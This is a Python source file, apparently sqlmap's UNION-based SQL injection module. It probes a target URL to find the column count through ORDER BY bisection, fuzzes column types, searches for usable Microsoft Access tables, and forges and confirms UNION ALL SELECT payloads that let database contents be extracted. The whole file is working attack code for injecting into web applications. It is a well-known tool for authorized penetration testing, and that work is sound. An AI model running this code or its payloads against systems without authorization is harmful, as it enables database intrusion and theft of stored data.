#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import itertools
import logging
import random
import re

from lib.core.agent import agent
from lib.core.common import average
from lib.core.common import Backend
from lib.core.common import getFileItems
from lib.core.common import getPublicTypeMembers
from lib.core.common import isNullValue
from lib.core.common import listToStrValue
from lib.core.common import popValue
from lib.core.common import pushValue
from lib.core.common import randomInt
from lib.core.common import randomStr
from lib.core.common import readInput
from lib.core.common import removeReflectiveValues
from lib.core.common import safeSQLIdentificatorNaming
from lib.core.common import setTechnique
from lib.core.common import singleTimeLogMessage
from lib.core.common import singleTimeWarnMessage
from lib.core.common import stdev
from lib.core.common import wasLastResponseDBMSError
from lib.core.compat import xrange
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import paths
from lib.core.data import queries
from lib.core.decorators import stackedmethod
from lib.core.dicts import FROM_DUMMY_TABLE
from lib.core.enums import DBMS
from lib.core.enums import FUZZ_UNION_COLUMN
from lib.core.enums import HEURISTIC_TEST
from lib.core.enums import PAYLOAD
from lib.core.settings import ACCESS_UNION_TABLES_LIMIT
from lib.core.settings import FUZZ_UNION_ERROR_REGEX
from lib.core.settings import FUZZ_UNION_MAX_COLUMNS
from lib.core.settings import FUZZ_UNION_MAX_REQUESTS
from lib.core.settings import LIMITED_ROWS_TEST_NUMBER
from lib.core.settings import MIN_RATIO
from lib.core.settings import MIN_STATISTICAL_RANGE
from lib.core.settings import MIN_UNION_RESPONSES
from lib.core.settings import NULL
from lib.core.settings import ORDER_BY_MAX
from lib.core.settings import ORDER_BY_STEP
from lib.core.settings import UNION_MIN_RESPONSE_CHARS
from lib.core.settings import UNION_STDEV_COEFF
from lib.core.unescaper import unescaper
from lib.request.comparison import comparison
from lib.request.connect import Connect as Request
from thirdparty.six.moves import http_client as _http_client

def _findUnionCharCount(comment, place, parameter, value, prefix, suffix, where=PAYLOAD.WHERE.ORIGINAL):
    """
    Finds number of columns affected by UNION based injection
    """
    retVal = None

    @stackedmethod
    def _orderByTechnique(lowerCount=None, upperCount=None):
        def _orderByProbe(cols):
            query = agent.prefixQuery("ORDER BY %s" % cols, prefix=prefix)
            query = agent.suffixQuery(query, suffix=suffix, comment=comment)
            payload = agent.payload(newValue=query, place=place, parameter=parameter, where=where)
            page, headers, code = Request.queryPage(payload, place=place, content=True, raise404=False)
            errored = any(re.search(_, page or "", re.I) and not re.search(_, kb.pageTemplate or "", re.I) for _ in ("(warning|error):", "order (by|clause)", "unknown column", "failed"))
            errored |= (code or 0) >= _http_client.BAD_REQUEST > (kb.originalCode or 0)
            return page, headers, code, errored

        lowCount = 1 if lowerCount is None else lowerCount
        highCount = randomInt() if upperCount is None else upperCount + 1

        lowPage, lowHeaders, lowCode, lowErrored = _orderByProbe(lowCount)
        highPage, highHeaders, highCode, highErrored = _orderByProbe(highCount)

        # When an out-of-range ORDER BY position visibly errors on this target, the column count can be
        # bisected on error presence alone - immune to result-set shifts caused by the injection context
        # (e.g. a LIKE '%...%' search whose matches change once the string literal is closed), which would
        # otherwise make the response-similarity oracle reject a still-valid position.
        errorOracle = highErrored and not lowErrored

        # Similarly, a stable page being changed only by an out-of-range position is a reliable sign too (e.g. generic
        # error message inside of a large page), while such small change is below the sensitivity of the comparison engine
        exactOracle = not errorOracle and kb.pageStable and where == PAYLOAD.WHERE.ORIGINAL and lowPage == kb.pageTemplate != highPage

        def _orderByValid(page, headers, code, errored):
            if re.search(r"data types cannot be compared or sorted", page or "", re.I):
                return True
            if errored:
                return False
            if exactOracle:
                return page == kb.pageTemplate
            return errorOracle or (not kb.heavilyDynamic and comparison(page, headers, code))

        def _orderByTest(cols):
            return _orderByValid(*_orderByProbe(cols))

        if not _orderByValid(lowPage, lowHeaders, lowCode, lowErrored):
            return None
        elif _orderByValid(highPage, highHeaders, highCode, highErrored):
            return False    # Note: positions are not being checked (e.g. SAP MaxDB in case of a single row)
        else:
            infoMsg = "'ORDER BY' technique appears to be usable. "
            infoMsg += "This should reduce the time needed "
            infoMsg += "to find the right number "
            infoMsg += "of query columns. Automatically extending the "
            infoMsg += "range for current UNION query injection technique test"
            singleTimeLogMessage(infoMsg)

            lowCols, highCols = 1 if lowerCount is None else lowerCount, ORDER_BY_STEP if upperCount is None else highCount  # Note: exclusive (i.e. already found to be invalid)
            found = None
            while not found:
                if not conf.uCols and _orderByTest(highCols):
                    lowCols = highCols
                    highCols += ORDER_BY_STEP

                    if highCols > ORDER_BY_MAX:
                        break
                else:
                    while not found:
                        mid = highCols - (highCols - lowCols) // 2
                        if _orderByTest(mid):
                            lowCols = mid
                        else:
                            highCols = mid
                        if (highCols - lowCols) < 2:
                            found = lowCols

            # Note: page with a reflected payload can be changed by the length of a position itself (e.g. 1000 being longer than 999), hence checking with a valid one of the same length (e.g. 0001)
            if found and len(str(found + 1)) > len(str(found)) and not _orderByTest("1".zfill(len(str(found + 1)))):
                return None

            return found

    try:
        pushValue(kb.errorIsNone)
        kb.errorIsNone = False
        lowerCount, upperCount = conf.uColsStart, conf.uColsStop

        if kb.orderByColumns is None and (lowerCount == 1 or conf.uCols):  # Note: ORDER BY is not bullet-proof
            found = _orderByTechnique(lowerCount, upperCount) if conf.uCols else _orderByTechnique()

            if found:
                kb.orderByColumns = found
                infoMsg = "target URL appears to have %d column%s in query" % (found, 's' if found > 1 else "")
                singleTimeLogMessage(infoMsg)
                return found
            elif kb.futileUnion and not (found is False and kb.heuristicTest == HEURISTIC_TEST.POSITIVE):
                return None

        if abs(upperCount - lowerCount) < MIN_UNION_RESPONSES:
            upperCount = lowerCount + MIN_UNION_RESPONSES

        pages, responses = {}, []

        for count in xrange(lowerCount, upperCount + 1):
            query = agent.forgeUnionQuery('', -1, count, comment, prefix, suffix, kb.uChar, where)
            payload = agent.payload(place=place, parameter=parameter, newValue=query, where=where)
            page, headers, code = Request.queryPage(payload, place=place, content=True, raise404=False)

            if not isNullValue(kb.uChar):
                pages[count] = page

            responses.append((count, page, headers, code))

        items = [(_[0], comparison(*_[1:], getRatioValue=True) or MIN_RATIO) for _ in responses]

        # Note: string found for other technique is missing in all responses if just the injected row is being shown
        if conf.string and all(_[1] == MIN_RATIO for _ in items):
            pushValue(conf.string)
            conf.string = None
            try:
                items = [(_[0], comparison(*_[1:], getRatioValue=True) or MIN_RATIO) for _ in responses]
            finally:
                conf.string = popValue()

        ratios = [_[1] for _ in items]
        min_, max_ = min(ratios), max(ratios)

        if not isNullValue(kb.uChar):
            value = re.escape(kb.uChar.strip("'"))
            for regex in (value, r'>\s*%s\s*<' % value):
                contains = [count for count, content in pages.items() if re.search(regex, content or "", re.IGNORECASE) is not None]
                if len(contains) == 1:
                    retVal = contains[0]
                    break

        if not retVal:
            if min_ in ratios:
                ratios.pop(ratios.index(min_))
            if max_ in ratios:
                ratios.pop(ratios.index(max_))

            minItem, maxItem = None, None

            for item in items:
                if item[1] == min_:
                    minItem = item
                elif item[1] == max_:
                    maxItem = item

            if all(_ == min_ and _ != max_ for _ in ratios):
                retVal = maxItem[0]

            elif all(_ != min_ and _ == max_ for _ in ratios):
                retVal = minItem[0]

            elif abs(max_ - min_) >= MIN_STATISTICAL_RANGE:
                deviation = stdev(ratios)

                if deviation is not None:
                    lower, upper = average(ratios) - UNION_STDEV_COEFF * deviation, average(ratios) + UNION_STDEV_COEFF * deviation

                    if min_ < lower:
                        retVal = minItem[0]

                    if max_ > upper:
                        if retVal is None or abs(max_ - upper) > abs(min_ - lower):
                            retVal = maxItem[0]
    finally:
        kb.errorIsNone = popValue()

    if retVal:
        infoMsg = "target URL appears to be UNION injectable with %d columns" % retVal
        singleTimeLogMessage(infoMsg, logging.INFO, re.sub(r"\d+", 'N', infoMsg))

    return retVal

def _fuzzUnionCols(place, parameter, prefix, suffix):
    retVal = None

    if Backend.getIdentifiedDbms() and not re.search(FUZZ_UNION_ERROR_REGEX, kb.pageTemplate or "") and kb.orderByColumns:
        comment = queries[Backend.getIdentifiedDbms()].comment.query

        choices = getPublicTypeMembers(FUZZ_UNION_COLUMN, True)
        random.shuffle(choices)

        attempts = 0
        for candidate in itertools.product(choices, repeat=kb.orderByColumns):
            if retVal or attempts >= FUZZ_UNION_MAX_REQUESTS:  # bound the exponential type-combination search
                break
            elif FUZZ_UNION_COLUMN.STRING not in candidate:
                continue
            else:
                attempts += 1
                candidate = [_.replace(FUZZ_UNION_COLUMN.INTEGER, str(randomInt())).replace(FUZZ_UNION_COLUMN.STRING, "'%s'" % randomStr(20)) for _ in candidate]

            query = agent.prefixQuery("UNION ALL SELECT %s%s" % (','.join(candidate), FROM_DUMMY_TABLE.get(Backend.getIdentifiedDbms(), "")), prefix=prefix)
            query = agent.suffixQuery(query, suffix=suffix, comment=comment)
            payload = agent.payload(newValue=query, place=place, parameter=parameter, where=PAYLOAD.WHERE.NEGATIVE)
            page, headers, code = Request.queryPage(payload, place=place, content=True, raise404=False)

            if not re.search(FUZZ_UNION_ERROR_REGEX, page or ""):
                for column in candidate:
                    if column.startswith("'") and column.strip("'") in (page or ""):
                        retVal = [(_ if _ != column else "%s") for _ in candidate]
                        break

    return retVal

def _findUnionTable(place, parameter, prefix, suffix, comment, count):
    """
    Finds a table usable inside of the (mandatory) FROM clause (Note: used for Microsoft Access, where none is guaranteed to be readable)
    """

    if kb.unionTableTried == (place, parameter):
        return False

    kb.unionTableTried = (place, parameter)

    infoMsg = "searching for a table usable in UNION query"
    logger.info(infoMsg)

    tables = ["MSysAccessStorage", "MSysAccessXML"]
    tables.extend(safeSQLIdentificatorNaming(_, True) for _ in (conf.tbl or "").split(',') if _)
    tables.extend(safeSQLIdentificatorNaming(_, True) for _ in getFileItems(paths.COMMON_TABLES, unique=True)[:ACCESS_UNION_TABLES_LIMIT])

    for table in tables:
        phrase = randomStr(UNION_MIN_RESPONSE_CHARS)

        # Note: exactly one row, regardless of the table's content
        kb.tableFrom = "(SELECT COUNT(*) FROM %s)" % table
        query = agent.forgeUnionQuery(unescaper.escape("'%s'" % phrase), -1, count, comment, prefix, suffix, unescaper.escape("'%s'" % phrase), PAYLOAD.WHERE.NEGATIVE)
        payload = agent.payload(place=place, parameter=parameter, newValue=query, where=PAYLOAD.WHERE.NEGATIVE)
        page, headers, _ = Request.queryPage(payload, place=place, content=True, raise404=False)

        if phrase in "%s%s" % (page or "", listToStrValue(headers.headers if headers else None) or ""):
            infoMsg = "table '%s' is going to be used in UNION query" % table
            logger.info(infoMsg)
            return True

    kb.tableFrom = None

    return False

def _unionPosition(comment, place, parameter, prefix, suffix, count, where=PAYLOAD.WHERE.ORIGINAL):
    validPayload = None
    vector = None

    positions = [_ for _ in xrange(0, count)]

    # Unbiased approach for searching appropriate usable column
    random.shuffle(positions)

    steps = [(UNION_MIN_RESPONSE_CHARS << 2, None, None), (UNION_MIN_RESPONSE_CHARS, None, None)]

    # Note: generic concatenation (i.e. CONCAT()) is not supported on SQLite < 3.44
    if not Backend.getIdentifiedDbms():
        steps.append((UNION_MIN_RESPONSE_CHARS, DBMS.SQLITE, None))

    # Note: regular string can't be merged with a national character set column (e.g. NVARCHAR2) on Oracle (i.e. ORA-12704)
    if Backend.getIdentifiedDbms() == DBMS.ORACLE and kb.unionTemplate is None:
        steps.append((UNION_MIN_RESPONSE_CHARS, None, "TO_NCHAR(%s)"))

    for charCount, dbms, wrapper in steps:
        if vector:
            break

        if dbms:
            Backend.forceDbms(dbms)

        # For each column of the table (# of NULL) perform a request using
        # the UNION ALL SELECT statement to test it the target URL is
        # affected by an exploitable union SQL injection vulnerability
        for position in positions:
            if wrapper:
                kb.unionTemplate = [wrapper if _ == position else kb.uChar for _ in xrange(count)]

            # Prepare expression with delimiters
            randQuery = randomStr(charCount)
            phrase = ("%s%s%s" % (kb.chars.start, randQuery, kb.chars.stop)).lower()
            randQueryProcessed = agent.concatQuery("\'%s\'" % randQuery)
            randQueryUnescaped = unescaper.escape(randQueryProcessed)

            if dbms:
                randQueryUnescaped += "||SUBSTR(SQLITE_VERSION(),1,0)"  # Note: empty string on SQLite, error on others

            # Forge the union SQL injection request
            query = agent.forgeUnionQuery(randQueryUnescaped, position, count, comment, prefix, suffix, kb.uChar, where, collate=True)
            payload = agent.payload(place=place, parameter=parameter, newValue=query, where=where)

            # Perform the request
            page, headers, _ = Request.queryPage(payload, place=place, content=True, raise404=False)
            content = ("%s%s" % (removeReflectiveValues(page, payload) or "", removeReflectiveValues(listToStrValue(headers.headers if headers else None), payload, True) or "")).lower()

            if content and phrase in content:
                validPayload = payload
                kb.unionDuplicates = len(re.findall(phrase, content, re.I)) > 1
                vector = (position, count, comment, prefix, suffix, kb.uChar, where, kb.unionDuplicates, conf.forcePartial, kb.tableFrom, kb.unionTemplate)

                if where == PAYLOAD.WHERE.ORIGINAL:
                    # Prepare expression with delimiters
                    randQuery2 = randomStr(charCount)
                    phrase2 = ("%s%s%s" % (kb.chars.start, randQuery2, kb.chars.stop)).lower()
                    randQueryProcessed2 = agent.concatQuery("\'%s\'" % randQuery2)
                    randQueryUnescaped2 = unescaper.escape(randQueryProcessed2)

                    # Confirm that it is a full union SQL injection
                    query = agent.forgeUnionQuery(randQueryUnescaped, position, count, comment, prefix, suffix, kb.uChar, where, multipleUnions=randQueryUnescaped2, collate=True)
                    payload = agent.payload(place=place, parameter=parameter, newValue=query, where=where)

                    # Perform the request
                    page, headers, _ = Request.queryPage(payload, place=place, content=True, raise404=False)
                    content = ("%s%s" % (page or "", listToStrValue(headers.headers if headers else None) or "")).lower()

                    if not all(_ in content for _ in (phrase, phrase2)):
                        vector = (position, count, comment, prefix, suffix, kb.uChar, where, kb.unionDuplicates, True, kb.tableFrom, kb.unionTemplate)
                    elif not kb.unionDuplicates:
                        fromTable = " FROM (%s) AS %s" % (" UNION ".join("SELECT %d%s%s" % (_, " FROM %s" % kb.tableFrom if kb.tableFrom else FROM_DUMMY_TABLE.get(Backend.getIdentifiedDbms(), ""), " AS %s" % randomStr() if _ == 0 else "") for _ in xrange(LIMITED_ROWS_TEST_NUMBER)), randomStr())

                        # Check for limited row output
                        query = agent.forgeUnionQuery(randQueryUnescaped, position, count, comment, prefix, suffix, kb.uChar, where, fromTable=fromTable, collate=True)
                        payload = agent.payload(place=place, parameter=parameter, newValue=query, where=where)

                        # Perform the request
                        page, headers, _ = Request.queryPage(payload, place=place, content=True, raise404=False)
                        content = ("%s%s" % (removeReflectiveValues(page, payload) or "", removeReflectiveValues(listToStrValue(headers.headers if headers else None), payload, True) or "")).lower()
                        if content.count(phrase) > 0 and content.count(phrase) < LIMITED_ROWS_TEST_NUMBER:
                            warnMsg = "output with limited number of rows detected. Switching to partial mode"
                            logger.warning(warnMsg)
                            vector = (position, count, comment, prefix, suffix, kb.uChar, where, kb.unionDuplicates, True, kb.tableFrom, kb.unionTemplate)

                unionErrorCase = kb.errorIsNone and wasLastResponseDBMSError()

                if unionErrorCase and count > 1:
                    warnMsg = "combined UNION/error-based SQL injection case found on "
                    warnMsg += "column %d. sqlmap will try to find another " % (position + 1)
                    warnMsg += "column with better characteristics"
                    logger.warning(warnMsg)
                else:
                    break

        if dbms:
            Backend.flushForcedDbms()

            if vector:
                Backend.setDbms(dbms)

        if wrapper:
            kb.unionTemplate = vector[-1] if vector else None     # Note: search could have continued after the found one

    return validPayload, vector

def _unionConfirm(comment, place, parameter, prefix, suffix, count):
    validPayload = None
    vector = None

    # Confirm the union SQL injection and get the exact column
    # position which can be used to extract data
    validPayload, vector = _unionPosition(comment, place, parameter, prefix, suffix, count)

    # Assure that the above function found the exploitable full union
    # SQL injection position
    if not validPayload:
        validPayload, vector = _unionPosition(comment, place, parameter, prefix, suffix, count, where=PAYLOAD.WHERE.NEGATIVE)

    # Note: only some of the rows are being shown, while their order is not guaranteed (e.g. TiDB), hence better without the original ones
    elif vector[8] and not conf.forcePartial:
        _ = _unionPosition(comment, place, parameter, prefix, suffix, count, where=PAYLOAD.WHERE.NEGATIVE)
        if all(_):
            validPayload, vector = _

    return validPayload, vector

def _unionTestByCharBruteforce(comment, place, parameter, value, prefix, suffix):
    """
    This method tests if the target URL is affected by an union
    SQL injection vulnerability. The test is done up to 50 columns
    on the target database table
    """

    validPayload = None
    vector = None
    orderBy = kb.orderByColumns
    uChars = (conf.uChar, kb.uChar)
    where = PAYLOAD.WHERE.ORIGINAL if isNullValue(kb.uChar) else PAYLOAD.WHERE.NEGATIVE

    # In case that user explicitly stated number of columns affected
    if conf.uColsStop == conf.uColsStart:
        count = conf.uColsStart
    else:
        count = _findUnionCharCount(comment, place, parameter, value, prefix, suffix, where)

    if count:
        validPayload, vector = _unionConfirm(comment, place, parameter, prefix, suffix, count)

        if not all((validPayload, vector)) and Backend.isDbms(DBMS.ACCESS) and kb.orderByColumns and not conf.uFrom and _findUnionTable(place, parameter, prefix, suffix, comment, count):
            validPayload, vector = _unionConfirm(comment, place, parameter, prefix, suffix, count)

        if not all((validPayload, vector)) and not all((conf.uChar, conf.dbms, kb.unionTemplate)):
            if Backend.getIdentifiedDbms() and kb.orderByColumns and kb.orderByColumns < FUZZ_UNION_MAX_COLUMNS:
                if kb.fuzzUnionTest is None:
                    msg = "do you want to (re)try to find proper "
                    msg += "UNION column types with a fuzzy test? [Y/n] "

                    kb.fuzzUnionTest = readInput(msg, default='Y', boolean=True)
                    if kb.fuzzUnionTest:
                        kb.unionTemplate = _fuzzUnionCols(place, parameter, prefix, suffix)

                        # apply the discovered per-column type template through a normal confirmation so
                        # the resulting vector (and later extraction) is built with type-compatible columns
                        if kb.unionTemplate:
                            validPayload, vector = _unionConfirm(comment, place, parameter, prefix, suffix, len(kb.unionTemplate))

            warnMsg = "if UNION based SQL injection is not detected, "
            warnMsg += "please consider "

            if not all((validPayload, vector)) and not conf.uChar and count > 1 and kb.uChar == NULL and conf.uValues is None:
                message = "injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n] "

                if not readInput(message, default='Y', boolean=True):
                    warnMsg += "usage of option '--union-char' "
                    warnMsg += "(e.g. '--union-char=1') "
                else:
                    conf.uChar = kb.uChar = str(randomInt(2))
                    validPayload, vector = _unionConfirm(comment, place, parameter, prefix, suffix, count)

            if Backend.isDbms(DBMS.ACCESS) and not conf.uFrom:
                warnMsg += "%susage of option '--union-from' (e.g. '--union-from=users') " % ("" if warnMsg.endswith("consider ") else "and/or ")

            elif not conf.dbms:
                if not warnMsg.endswith("consider "):
                    warnMsg += "and/or try to force the "
                else:
                    warnMsg += "forcing the "
                warnMsg += "back-end DBMS (e.g. '--dbms=mysql') "

            if not all((validPayload, vector)) and not warnMsg.endswith("consider "):
                singleTimeWarnMessage(warnMsg)

        if orderBy is None and kb.orderByColumns is not None and not all((validPayload, vector)):  # discard ORDER BY results (not usable - e.g. maybe invalid altogether)
            conf.uChar, kb.uChar = uChars
            validPayload, vector = _unionTestByCharBruteforce(comment, place, parameter, value, prefix, suffix)

    return validPayload, vector

@stackedmethod
def unionTest(comment, place, parameter, value, prefix, suffix):
    """
    This method tests if the target URL is affected by an union
    SQL injection vulnerability. The test is done up to 3*50 times
    """

    if conf.direct:
        return

    negativeLogic = kb.negativeLogic
    setTechnique(PAYLOAD.TECHNIQUE.UNION)

    kb.unionTemplate = None  # reset any per-column type template carried over from a previous parameter

    try:
        if negativeLogic:
            pushValue(kb.negativeLogic)
            pushValue(conf.string)
            pushValue(conf.code)

            kb.negativeLogic = False
            conf.string = conf.code = None

        validPayload, vector = _unionTestByCharBruteforce(comment, place, parameter, value, prefix, suffix)
    finally:
        if negativeLogic:
            conf.code = popValue()
            conf.string = popValue()
            kb.negativeLogic = popValue()

    if validPayload:
        validPayload = agent.removePayloadDelimiters(validPayload)

    return validPayload, vector
